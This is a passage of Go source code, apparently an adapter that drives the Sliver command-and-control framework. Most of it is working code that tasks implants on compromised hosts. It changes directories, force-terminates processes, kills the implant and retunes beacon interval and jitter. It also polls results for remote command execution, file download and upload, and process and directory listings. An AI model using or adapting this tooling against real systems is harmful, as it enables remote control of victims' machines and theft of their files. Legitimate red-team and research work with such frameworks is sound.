		return outcome{Done: true, Stdout: []byte(res.GetPath())}, nil
	case "cd":
		res, err := rpc.Cd(ctx, &sliverpb.CdReq{Path: spec.Path, Request: r})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		return outcome{Done: true, Stdout: []byte(res.GetPath())}, nil
	case "terminate_process":
		res, err := rpc.Terminate(ctx, &sliverpb.TerminateReq{Pid: int32(spec.Pid), Force: true, Request: r})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		return outcome{Done: true, Stdout: []byte(fmt.Sprintf("terminated pid %d", res.GetPid()))}, nil
	case "kill_implant":
		if _, err := rpc.Kill(ctx, &sliverpb.KillReq{Request: r}); err != nil {
			return outcome{}, err
		}
		return outcome{Done: true, Stdout: []byte("kill requested")}, nil
	case "reconfigure":
		if spec.IntervalSeconds <= 0 {
			return outcome{}, errors.New("reconfigure requires a positive interval_seconds")
		}
		if spec.JitterPercent < 0 || spec.JitterPercent > 100 {
			return outcome{}, errors.New("reconfigure jitter_percent must be between 0 and 100")
		}
		intervalNS := int64(time.Duration(spec.IntervalSeconds) * time.Second)
		jitterNS := intervalNS * int64(spec.JitterPercent) / 100
		res, err := rpc.Reconfigure(ctx, &sliverpb.ReconfigureReq{
			BeaconInterval: intervalNS,
			BeaconJitter:   jitterNS,
			Request:        r,
		})
		if err != nil {
			return outcome{}, err
		}
		if id := taskID(res.GetResponse()); id != "" {
			return outcome{Done: false, ExternalTaskID: id}, nil
		}
		return outcome{Done: true, Stdout: []byte("reconfigure requested")}, nil
	default:
		return outcome{}, fmt.Errorf("unsupported task kind %q", spec.Kind)
	}
}

func cancelTask(ctx context.Context, rpc rpcpb.SliverRPCClient, req request) error {
	_, err := rpc.CancelBeaconTask(ctx, &clientpb.BeaconTask{ID: req.TaskID, BeaconID: req.ExternalID})
	return err
}

func pollTask(ctx context.Context, rpc rpcpb.SliverRPCClient, req request) (outcome, error) {
	task, err := rpc.GetBeaconTaskContent(ctx, &clientpb.BeaconTask{ID: req.TaskID, BeaconID: req.ExternalID})
	if err != nil {
		return outcome{}, err
	}
	switch strings.ToLower(task.GetState()) {
	case "pending", "sent":
		return outcome{Done: false, ExternalTaskID: req.TaskID}, nil
	case "canceled", "cancelled":
		return outcome{Done: true, ExternalTaskID: req.TaskID, Cancelled: true}, nil
	case "completed":
	default:
		return outcome{}, fmt.Errorf("unexpected beacon task state %q", task.GetState())
	}
	raw := task.GetResponse()
	switch req.Kind {
	case "exec":
		var res sliverpb.Execute
		if err := proto.Unmarshal(raw, &res); err != nil {
			return outcome{}, err
		}
		exit := int(res.GetStatus())
		return outcome{Done: true, Stdout: res.GetStdout(), Stderr: res.GetStderr(), ExitCode: &exit}, nil
	case "ls":
		var res sliverpb.Ls
		if err := proto.Unmarshal(raw, &res); err != nil {
			return outcome{}, err
		}
		return outcome{Done: true, Stdout: []byte(formatLs(&res))}, nil
	case "download":
		var res sliverpb.Download
		if err := proto.Unmarshal(raw, &res); err != nil {
			return outcome{}, err
		}
		return outcome{
			Done:         true,
			ArtifactData: res.GetData(),
			FileName:     path.Base(strings.ReplaceAll(res.GetPath(), `\`, "/")),
			ContentType:  "application/octet-stream",
		}, nil
	case "upload":
		var res sliverpb.Upload
		if err := proto.Unmarshal(raw, &res); err != nil {
			return outcome{}, err
		}
		return outcome{Done: true, Stdout: []byte(fmt.Sprintf("wrote %d file(s) to %s", res.GetWrittenFiles(), res.GetPath()))}, nil
	case "ps":
		var res sliverpb.Ps
		if err := proto.Unmarshal(raw, &res); err != nil {
			return outcome{}, err
		}
		return outcome{Done: true, Stdout: []byte(formatPs(&res))}, nil
	case "pwd", "cd":
		var res sliverpb.Pwd
		if err := proto.Unmarshal(raw, &res); err != nil {
			return outcome{}, err
		}
		return outcome{Done: true, Stdout: []byte(res.GetPath())}, nil
	case "terminate_process":
		var res sliverpb.Terminate
		if err := proto.Unmarshal(raw, &res); err != nil {
			return outcome{}, err
		}
		return outcome{Done: true, Stdout: []byte(fmt.Sprintf("terminated pid %d", res.GetPid()))}, nil
	default:
		return outcome{Done: true}, nil
	}
}

func formatLs(res *sliverpb.Ls) string {
	var b strings.Builder
	for _, f := range res.GetFiles() {
		mode := f.GetMode()
		if f.GetIsDir() {
			mode = "d" + mode
		}
		fmt.Fprintf(&b, "%-12s %12d %s %s\n", mode, f.GetSize(), time.Unix(f.GetModTime(), 0).UTC().Format(time.RFC3339), f.GetName())
	}
	return b.String()
}

func formatPs(res *sliverpb.Ps) string {
	var b strings.Builder
	for _, p := range res.GetProcesses() {
		fmt.Fprintf(&b, "%6d %6d %-16s %s\n", p.GetPid(), p.GetPpid(), p.GetOwner(), p.GetExecutable())
	}
	return b.String()
}
